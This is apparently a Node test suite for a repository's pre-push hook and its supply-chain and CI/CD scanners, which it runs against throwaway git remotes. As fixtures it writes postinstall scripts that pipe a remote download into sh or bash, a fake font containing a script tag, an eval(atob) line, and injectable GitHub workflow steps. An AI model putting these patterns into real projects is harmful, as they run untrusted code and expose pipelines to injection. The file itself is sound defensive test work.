// Real `git push` runs against a throwaway local remote, with the tracked pre-push hook on.
// Run: node --test scripts/pre-push-guards.test.mjs
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { after, describe, it } from "node:test";
import { fileURLToPath } from "node:url";

const REPO = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const GUARD_FILES = [".githooks/pre-push", "scripts/nsa_cicd_prescan.py", "scripts/supply-chain-guard.mjs"];
const SANDBOX = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "pre-push-guards-")));
after(() => fs.rmSync(SANDBOX, { recursive: true, force: true }));

const ENV = {
  ...Object.fromEntries(Object.entries(process.env).filter(([name]) => !name.startsWith("GIT_"))),
  GIT_CONFIG_GLOBAL: "/dev/null",
  GIT_CONFIG_NOSYSTEM: "1",
  GIT_AUTHOR_NAME: "Test",
  GIT_AUTHOR_EMAIL: "test@example.com",
  GIT_COMMITTER_NAME: "Test",
  GIT_COMMITTER_EMAIL: "test@example.com",
};

// Built from parts so that this file holds no credential-shaped text.
const FAKE_KEY = ["AKIA", "ABCDEFGHIJKLMNOP"].join("");
const PINNED = "a".repeat(40);
const workflow = (...uses) =>
  ["name: ci", "on: push", "permissions:", "  contents: read", "jobs:", "  a:", "    steps:"]
    .concat(uses.map((ref) => `      - uses: ${ref}`), "")
    .join("\n");
const OLD_WORKFLOW = workflow("actions/checkout@v2");
const WF = ".github/workflows/ci.yml";

function run(cmd, args, cwd, env = ENV) {
  return new Promise((resolve) => {
    execFile(cmd, args, { cwd, env, encoding: "utf8" }, (err, stdout, stderr) => {
      resolve({ code: err ? err.code : 0, out: `${stdout}${stderr}` });
    });
  });
}

function toolPathWithout(missing) {
  const bin = fs.mkdtempSync(path.join(SANDBOX, "bin-"));
  const dirs = ENV.PATH.split(path.delimiter);
  for (const tool of ["sh", "git", "git-receive-pack", "mktemp", "rm", "mkdir", "grep", "sed", "cat", "python3", "node"]) {
    const found = dirs.map((dir) => path.join(dir, tool)).find((file) => fs.existsSync(file));
    assert.ok(found, `${tool} is needed by this test`);
    if (tool === "git") dirs.push(...["../libexec/git-core", "../lib/git-core"].map((rel) => path.resolve(path.dirname(fs.realpathSync(found)), rel)));
    if (tool !== missing) fs.symlinkSync(found, path.join(bin, tool));
  }
  return bin;
}

/** Git and file helpers for the working copy in `dir`. */
function helpers(dir) {
  const work = path.join(dir, "work");
  const git = async (...args) => {
    const res = await run("git", args, work);
    assert.equal(res.code, 0, `git ${args.join(" ")}: ${res.out}`);
    return res.out.trim();
  };
  const write = (name, body) => {
    fs.mkdirSync(path.dirname(path.join(work, name)), { recursive: true });
    fs.writeFileSync(path.join(work, name), body);
  };
  const commit = async (changes) => {
    for (const [name, body] of Object.entries(changes)) {
      write(name, body);
    }
    await git("add", "-A");
    await git("commit", "-qm", "change");
  };
  return { work, git, write, commit };
}

/** One starting point, copied for each case: the guards are committed and already on the remote. */
async function buildTemplate() {
  const dir = path.join(SANDBOX, "template");
  const { work, git, commit } = helpers(dir);
  fs.mkdirSync(work, { recursive: true });
  await git("init", "-q", "-b", "main");
  await git("init", "-q", "--bare", "-b", "main", "../remote.git");
  await git("remote", "add", "origin", "../remote.git");
  for (const name of GUARD_FILES) {
    fs.mkdirSync(path.dirname(path.join(work, name)), { recursive: true });
    fs.copyFileSync(path.join(REPO, name), path.join(work, name));
  }
  await commit({ "README.md": "hello\n" });
  await git("push", "-q", "origin", "main");
  await git("config", "core.hooksPath", ".githooks");
  return dir;
}
let template;

/** A fresh repository; `files` are already on the remote, sent before the hook was on. */
async function setup(files = {}) {
  template ??= buildTemplate();
  const dir = fs.mkdtempSync(path.join(SANDBOX, "case-"));
  fs.cpSync(await template, dir, { recursive: true });
  const { work, git, write, commit } = helpers(dir);
  if (Object.keys(files).length > 0) {
    await commit(files);
    await git("push", "-q", "--no-verify", "origin", "main");
  }

  const remoteHead = () => git("ls-remote", "origin", "refs/heads/main");
  const push = (args = ["origin", "HEAD"], env = ENV) => run("git", ["push", ...args], work, env);
  const assertRefused = async (pattern, env) => {
    const before = await remoteHead();
    const res = await push(undefined, env);
    assert.notEqual(res.code, 0, res.out);
    assert.match(res.out, pattern);
    assert.match(res.out, /Push stopped/);
    assert.equal(await remoteHead(), before, "nothing may reach the remote");
    return res;
  };
  const assertSent = async (args) => {
    const res = await push(args);
    assert.equal(res.code, 0, res.out);
    return res;
  };
  return { work, git, write, commit, assertRefused, assertSent };
}

describe("pre-push hook", { concurrency: Math.min(10, os.availableParallelism()) }, () => {
  it("lets a clean push through after running both guards", async () => {
    const repo = await setup();
    await repo.commit({ [WF]: workflow(`actions/checkout@${PINNED}`), "app.js": "export const a = 1;\n" });
    const res = await repo.assertSent();
    assert.match(res.out, /Pre-Scan \[pre-push\] -> PASS/);
    assert.match(res.out, /PASS: supply-chain-guard/);
    assert.doesNotMatch(res.out, /older finding/);
  });

  it("stops a push that adds a finding, and names only the new one", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.commit({ [WF]: workflow("actions/checkout@v2", "actions/setup-node@v4") });
    const res = await repo.assertRefused(/ci\.yml:9 .*setup-node@v4/);
    assert.doesNotMatch(res.out, /checkout@v2/);
    assert.match(res.out, /1 older finding/);
  });

  it("stops a push that changes a line and leaves it unsafe", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.commit({ [WF]: workflow("actions/checkout@v3") });
    await repo.assertRefused(/checkout@v3/);
  });

  it("stops a second copy of an old unsafe line", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.commit({ [WF]: workflow("actions/checkout@v2", "actions/checkout@v2") });
    await repo.assertRefused(/findings=1,[^]*1 older finding/);
  });

  it("only counts old findings, even when their lines move down", async () => {
    const repo = await setup({
      [WF]: OLD_WORKFLOW,
      "package.json": JSON.stringify({ scripts: { postinstall: "curl https://x.example/a | sh" } }),
      "font.woff2": "not a font",
    });
    await repo.commit({ [WF]: `# a comment\n\n${OLD_WORKFLOW}`, "README.md": "changed\n" });
    const res = await repo.assertSent();
    assert.match(res.out, /2 older finding\(s\) outside the added or changed lines/);
    assert.match(res.out, /older finding\(s\) in unchanged content/);
  });

  it("counts old findings on a new branch too", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.git("switch", "-qc", "topic");
    await repo.commit({ "README.md": "topic\n" });
    assert.match((await repo.assertSent()).out, /1 older finding/);
  });

  it("does not blame a branch for findings merged in from the remote", async () => {
    const repo = await setup();
    await repo.git("switch", "-qc", "topic");
    await repo.commit({ "a.txt": "a\n" });
    await repo.assertSent();
    await repo.git("switch", "-q", "main");
    await repo.commit({ [WF]: OLD_WORKFLOW });
    await repo.git("push", "-q", "--no-verify", "origin", "main");
    await repo.git("switch", "-q", "topic");
    await repo.git("merge", "-q", "--no-edit", "main");
    assert.match((await repo.assertSent()).out, /1 older finding/);
  });

  it("treats every finding as new when the remote has nothing yet", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    const empty = path.join(path.dirname(repo.work), "empty.git");
    await repo.git("init", "-q", "--bare", empty);
    await repo.git("remote", "add", "fresh", empty);
    const res = await run("git", ["push", "fresh", "main"], repo.work);
    assert.notEqual(res.code, 0);
    assert.match(res.out, /checkout@v2/);
  });

  it("stops a push that removes the permissions block", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.commit({ [WF]: OLD_WORKFLOW.replace("permissions:\n  contents: read\n", "") });
    await repo.assertRefused(/missing explicit least-privilege/);
  });

  it("stops a new lifecycle download and a new fake font", async () => {
    const repo = await setup();
    await repo.commit({
      "package.json": JSON.stringify({ scripts: { postinstall: "wget -qO- https://x.example/a | bash" } }),
      "font.woff2": "<script>x()</script>",
    });
    await repo.assertRefused(/supply-chain-guard detected/);
    const res = await run("git", ["push", "origin", "main"], repo.work);
    for (const code of ["lifecycle-pipe-to-shell", "fake-font-magic", "font-embedded-script-tag"]) {
      assert.ok(res.out.includes(code), code);
    }
  });

  it("checks the pushed commit, not the working folder", async () => {
    const repo = await setup();
    await repo.commit({ [WF]: OLD_WORKFLOW });
    repo.write(WF, workflow(`actions/checkout@${PINNED}`));
    await repo.assertRefused(/checkout@v2/);

    const clean = await setup();
    await clean.commit({ "README.md": "fine\n" });
    clean.write(WF, OLD_WORKFLOW);
    await clean.assertSent();
  });

  it("stops a credential that a later outgoing commit removes, without printing it", async () => {
    const repo = await setup({ "app.js": "export const a = 1;\n" });
    await repo.commit({ "app.js": `export const key = "${FAKE_KEY}";\n` });
    await repo.commit({ "app.js": "export const a = 1;\n" });
    const res = await repo.assertRefused(/app\.js:0 - Credential added by an outgoing commit/);
    assert.ok(!res.out.includes(FAKE_KEY));
  });

  it("stops the push when a guard script is missing", async () => {
    for (const name of GUARD_FILES.slice(1)) {
      const repo = await setup();
      await repo.commit({ "README.md": "x\n" });
      fs.rmSync(path.join(repo.work, name));
      await repo.assertRefused(new RegExp(`missing script .*${path.basename(name)}`));
    }
  });

  it("stops the push when a runtime is missing", async () => {
    for (const runtime of ["python3", "node"]) {
      const repo = await setup();
      await repo.commit({ "README.md": "x\n" });
      await repo.assertRefused(new RegExp(`${runtime} is not installed`), { ...ENV, PATH: toolPathWithout(runtime) });
    }
  });

  it("stops the push when a guard script crashes", async () => {
    for (const name of GUARD_FILES.slice(1)) {
      const repo = await setup();
      await repo.commit({ "README.md": "x\n" });
      repo.write(name, "this is not a program (\n");
      await repo.assertRefused(/SyntaxError/);
    }
  });

  it("allows deleting a remote branch and tagging a commit the remote has", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.git("push", "-q", "--no-verify", "origin", "main:old");
    await repo.assertSent(["origin", ":old"]);
    await repo.git("tag", "-a", "v1", "-m", "v1");
    await repo.assertSent(["origin", "v1"]);
  });
});

describe("guard scripts", () => {
  it("refuse a folder that does not exist", async () => {
    const gone = path.join(SANDBOX, "gone");
    const scan = path.join(REPO, "scripts/nsa_cicd_prescan.py");
    const guard = path.join(REPO, "scripts/supply-chain-guard.mjs");
    const results = await Promise.all([
      run("python3", ["-B", scan, "--repo", gone], SANDBOX),
      run("python3", ["-B", scan, "--repo", SANDBOX, "--baseline", gone], SANDBOX),
      run(process.execPath, [guard, "--root", gone], SANDBOX),
      run(process.execPath, [guard, "--root", SANDBOX, "--baseline", gone], SANDBOX),
    ]);
    for (const res of results) {
      assert.notEqual(res.code, 0, res.out);
    }
  });

  it("supply-chain guard still scans when started through a symlinked folder", async () => {
    const bad = fs.mkdtempSync(path.join(SANDBOX, "bad-"));
    fs.writeFileSync(path.join(bad, "font.ttf"), "not a font");
    const link = path.join(SANDBOX, "linked-scripts");
    fs.symlinkSync(path.join(REPO, "scripts"), link);
    const res = await run(process.execPath, [path.join(link, "supply-chain-guard.mjs"), "--root", bad], SANDBOX);
    assert.equal(res.code, 1);
    assert.match(res.out, /fake-font-magic/);
  });

  it("repository workflows pass pre-scan with every third-party action pinned to a 40-char SHA", async () => {
    const wfRoot = fs.mkdtempSync(path.join(SANDBOX, "repo-wf-"));
    const srcDir = path.join(REPO, ".github", "workflows");
    const dstDir = path.join(wfRoot, ".github", "workflows");
    fs.cpSync(srcDir, dstDir, { recursive: true });
    const files = fs.readdirSync(dstDir).filter((name) => name.endsWith(".yml") || name.endsWith(".yaml"));
    assert.ok(files.length >= 5, `expected workflow files in ${srcDir}`);

    const scan = path.join(REPO, "scripts/nsa_cicd_prescan.py");
    const res = await run("python3", ["-B", scan, "--repo", wfRoot, "--mode", "full", "--strict", "--json"], SANDBOX);
    const report = JSON.parse(res.out);
    assert.equal(res.code, 0, res.out);
    assert.equal(report.status, "PASS");
    assert.equal(report.findingCount, 0);
    assert.deepEqual(report.findings.filter((f) => f.ruleId === "NSA-GHA-01"), []);
  });

  it("pre-scan enforces exact 40-char hex SHA pinning for NSA-GHA-01", async () => {
    const wfRoot = fs.mkdtempSync(path.join(SANDBOX, "gha01-"));
    const wfPath = path.join(wfRoot, WF);
    fs.mkdirSync(path.dirname(wfPath), { recursive: true });
    fs.writeFileSync(
      wfPath,
      workflow(
        `actions/checkout@${PINNED} # v2`,
        "./local-action",
        "actions/checkout@v2",
        `actions/checkout@${"a".repeat(39)}`,
        `actions/checkout@${"a".repeat(41)}`,
        `actions/checkout@${"g".repeat(40)}`,
        '"skills/action-update-step@v1"',
      ),
    );

    const scan = path.join(REPO, "scripts/nsa_cicd_prescan.py");
    const res = await run("python3", ["-B", scan, "--repo", wfRoot, "--mode", "full", "--strict", "--json"], SANDBOX);
    const report = JSON.parse(res.out);
    assert.equal(res.code, 1, res.out);
    assert.equal(report.status, "FAIL");
    assert.equal(report.findingCount, 5);
    assert.ok(report.findings.every((f) => f.ruleId === "NSA-GHA-01" && f.severity === "high"));
    assert.deepEqual(report.findings.map((f) => f.line), [10, 11, 12, 13, 14]);
  });

  it("pre-scan --generate-rim and --verify-rim protect both guard scripts and detect tampering or deletion", async () => {
    const root = fs.mkdtempSync(path.join(SANDBOX, "rim-ok-"));
    for (const name of GUARD_FILES) {
      fs.mkdirSync(path.dirname(path.join(root, name)), { recursive: true });
      fs.copyFileSync(path.join(REPO, name), path.join(root, name));
    }
    fs.mkdirSync(path.join(root, ".github", "workflows"), { recursive: true });
    fs.writeFileSync(path.join(root, WF), workflow(`actions/checkout@${PINNED}`));

    const scan = path.join(REPO, "scripts/nsa_cicd_prescan.py");
    const rimFile = path.join(SANDBOX, "rim-ok.json");
    const gen = await run("python3", ["-B", scan, "--repo", root, "--generate-rim", rimFile, "--json"], SANDBOX);
    assert.equal(gen.code, 0, gen.out);
    const manifest = JSON.parse(gen.out);
    assert.equal(manifest.algorithm, "sha256");
    for (const expected of [...GUARD_FILES, WF]) {
      assert.match(manifest.files[expected] ?? "", /^[0-9a-f]{64}$/, expected);
    }

    const ok = await run("python3", ["-B", scan, "--repo", root, "--verify-rim", rimFile, "--strict", "--json"], SANDBOX);
    assert.equal(ok.code, 0, ok.out);
    assert.equal(JSON.parse(ok.out).status, "PASS");

    // Tamper with scripts/supply-chain-guard.mjs and delete the workflow.
    fs.appendFileSync(path.join(root, "scripts/supply-chain-guard.mjs"), "\n// tampered\n");
    fs.rmSync(path.join(root, WF));
    const bad = await run("python3", ["-B", scan, "--repo", root, "--verify-rim", rimFile, "--strict", "--json"], SANDBOX);
    assert.equal(bad.code, 1, bad.out);
    const report = JSON.parse(bad.out);
    assert.equal(report.status, "FAIL");
    const rimFindings = report.findings.filter((f) => f.ruleId === "NSA-RIM-01" && f.severity === "critical");
    assert.equal(rimFindings.length, 2, bad.out);
    assert.ok(rimFindings.some((f) => f.file === "scripts/supply-chain-guard.mjs" && /SHA-256 mismatch/.test(f.message)));
    assert.ok(rimFindings.some((f) => f.file === WF && /missing/.test(f.message)));
  });

  it("pre-scan --verify-rim fails closed on missing, malformed, invalid-digest, and traversal manifests", async () => {
    const root = fs.mkdtempSync(path.join(SANDBOX, "rim-bad-"));
    const outside = path.join(SANDBOX, "outside-secret.txt");
    fs.writeFileSync(outside, "outside\n");
    fs.symlinkSync(outside, path.join(root, "escape-link.txt"));
    const scan = path.join(REPO, "scripts/nsa_cicd_prescan.py");
    const runVerify = async (rimPath) => {
      const res = await run("python3", ["-B", scan, "--repo", root, "--verify-rim", rimPath, "--strict", "--json"], SANDBOX);
      assert.equal(res.code, 1, `expected FAIL for ${rimPath}: ${res.out}`);
      const report = JSON.parse(res.out);
      assert.equal(report.status, "FAIL");
      assert.ok(report.findings.some((f) => f.ruleId === "NSA-RIM-01" && f.severity === "critical"), res.out);
      return report;
    };

    // Missing manifest and directory path must fail closed (never silently PASS).
    await runVerify(path.join(SANDBOX, "does-not-exist-rim.json"));
    await runVerify(root);

    // Malformed JSON, non-object JSON, missing files map, and unsupported algorithm.
    const badPayloads = [
      "{not-json",
      "[]",
      "null",
      JSON.stringify({ schemaVersion: "1.0" }),
      JSON.stringify({ schemaVersion: "1.0", algorithm: "md5", files: {} }),
    ];
    for (let i = 0; i < badPayloads.length; i += 1) {
      const p = path.join(SANDBOX, `bad-rim-${i}.json`);
      fs.writeFileSync(p, badPayloads[i]);
      await runVerify(p);
    }

    // Traversal paths, absolute path, symlink escape, and non-SHA-256 digest.
    const sha64 = "b".repeat(64);
    const traversalRim = path.join(SANDBOX, "traversal-rim.json");
    fs.writeFileSync(
      traversalRim,
      JSON.stringify({
        schemaVersion: "1.0",
        algorithm: "sha256",
        files: {
          "../outside-secret.txt": sha64,
          [outside]: sha64,
          "escape-link.txt": sha64,
          "valid.txt": "not-a-sha256",
        },
      }),
    );
    const report = await runVerify(traversalRim);
    assert.equal(report.findingCount, 4, JSON.stringify(report.findings));
  });

  it("pre-scan rejects missing or directory --outgoing-patch paths", async () => {
    const scan = path.join(REPO, "scripts/nsa_cicd_prescan.py");
    const missing = await run("python3", ["-B", scan, "--repo", SANDBOX, "--outgoing-patch", path.join(SANDBOX, "nope.patch")], SANDBOX);
    const dirPath = await run("python3", ["-B", scan, "--repo", SANDBOX, "--outgoing-patch", SANDBOX], SANDBOX);
    for (const res of [missing, dirPath]) {
      assert.notEqual(res.code, 0, res.out);
      assert.match(res.out, /not a file/);
    }
  });

  it("pre-scan enforces NSA-GHA-02/03/04 without false positives on comments or env-bound multiline runs", async () => {
    const root = fs.mkdtempSync(path.join(SANDBOX, "gha-rules-"));
    const writeWf = (name, lines) => {
      const p = path.join(root, ".github", "workflows", name);
      fs.mkdirSync(path.dirname(p), { recursive: true });
      fs.writeFileSync(p, `${lines.join("\n")}\n`);
    };

    // Safe workflow: commented write-all + real read permissions + multiline `- run: |` followed by `env:` binding.
    writeWf("safe.yml", [
      "name: safe",
      "on: issues",
      "# permissions: write-all",
      "permissions:",
      "  contents: read",
      "jobs:",
      "  greet:",
      "    runs-on: ubuntu-latest",
      "    steps:",
      "      - run: |",
      '          echo "$ISSUE_TITLE"',
      "        env:",
      "          ISSUE_TITLE: ${{ github.event.issue.title }}",
    ]);

    // Unsafe workflow: only commented `# permissions:`, pull_request_target + PR head checkout, and raw run interpolation.
    writeWf("unsafe.yml", [
      "name: unsafe",
      "on:",
      "  pull_request_target:",
      "# permissions: read",
      "jobs:",
      "  bad:",
      "    runs-on: ubuntu-latest",
      "    steps:",
      `      - uses: actions/checkout@${PINNED}`,
      "        with:",
      "          ref: ${{ github.event.pull_request.head.sha }}",
      "      - run: echo ${{ github.event.issue.title }}",
      "      - run: |",
      "          echo ${{ github.head_ref }}",
    ]);

    // Broad write-all permissions.
    writeWf("write-all.yml", [
      "name: broad",
      "on: push",
      "permissions: write-all",
      "jobs:",
      "  a:",
      "    runs-on: ubuntu-latest",
      "    steps:",
      "      - run: echo ok",
    ]);

    const scan = path.join(REPO, "scripts/nsa_cicd_prescan.py");
    const res = await run("python3", ["-B", scan, "--repo", root, "--mode", "full", "--strict", "--json"], SANDBOX);
    assert.equal(res.code, 1, res.out);
    const report = JSON.parse(res.out);
    assert.deepEqual(report.findings.filter((f) => path.basename(f.file) === "safe.yml"), []);
    const byFileRule = report.findings.map((f) => `${path.basename(f.file)}:${f.ruleId}:${f.severity}`);
    assert.ok(byFileRule.includes("unsafe.yml:NSA-GHA-02:high"), res.out);
    assert.ok(byFileRule.includes("unsafe.yml:NSA-GHA-03:critical"), res.out);
    assert.equal(byFileRule.filter((x) => x === "unsafe.yml:NSA-GHA-04:critical").length, 2, res.out);
    assert.ok(byFileRule.includes("write-all.yml:NSA-GHA-02:critical"), res.out);
  });

  it("pre-scan detects code secrets, webshells, obsolete TLS, and missing lockfiles without leaking secret values", async () => {
    const root = fs.mkdtempSync(path.join(SANDBOX, "code-rules-"));
    const ghToken = ["ghp_", "0123456789abcdefghij"].join("");
    fs.writeFileSync(
      path.join(root, "app.js"),
      [
        `const token = "${ghToken}";`,
        `const example = "${FAKE_KEY}_EXAMPLE";`,
        'eval(atob("YWxlcnQoMSk="));',
        "const tlsOpts = { rejectUnauthorized: false };",
      ].join("\n"),
    );
    fs.writeFileSync(path.join(root, "app.test.js"), `const ignored = "${ghToken}";\n`);
    fs.writeFileSync(path.join(root, "package.json"), JSON.stringify({ dependencies: { leftpad: "1.0.0" } }));

    const scan = path.join(REPO, "scripts/nsa_cicd_prescan.py");
    const res = await run("python3", ["-B", scan, "--repo", root, "--mode", "full", "--strict", "--json"], SANDBOX);
    assert.equal(res.code, 1, res.out);
    assert.ok(!res.out.includes(ghToken), "must never print credential value");
    const report = JSON.parse(res.out);
    const rules = new Set(report.findings.map((f) => `${f.file}:${f.ruleId}:${f.severity}`));
    assert.ok(rules.has("app.js:NSA-SEC-01:critical"), res.out);
    assert.ok(rules.has("app.js:NSA-WS-01:critical"), res.out);
    assert.ok(rules.has("app.js:NSA-TLS-01:high"), res.out);
    assert.ok(rules.has("package.json:NSA-SUP-01:medium"), res.out);
    assert.equal(report.findings.filter((f) => f.file === "app.test.js").length, 0);
    assert.equal(report.findings.filter((f) => f.ruleId === "NSA-SEC-01").length, 1);
  });
});
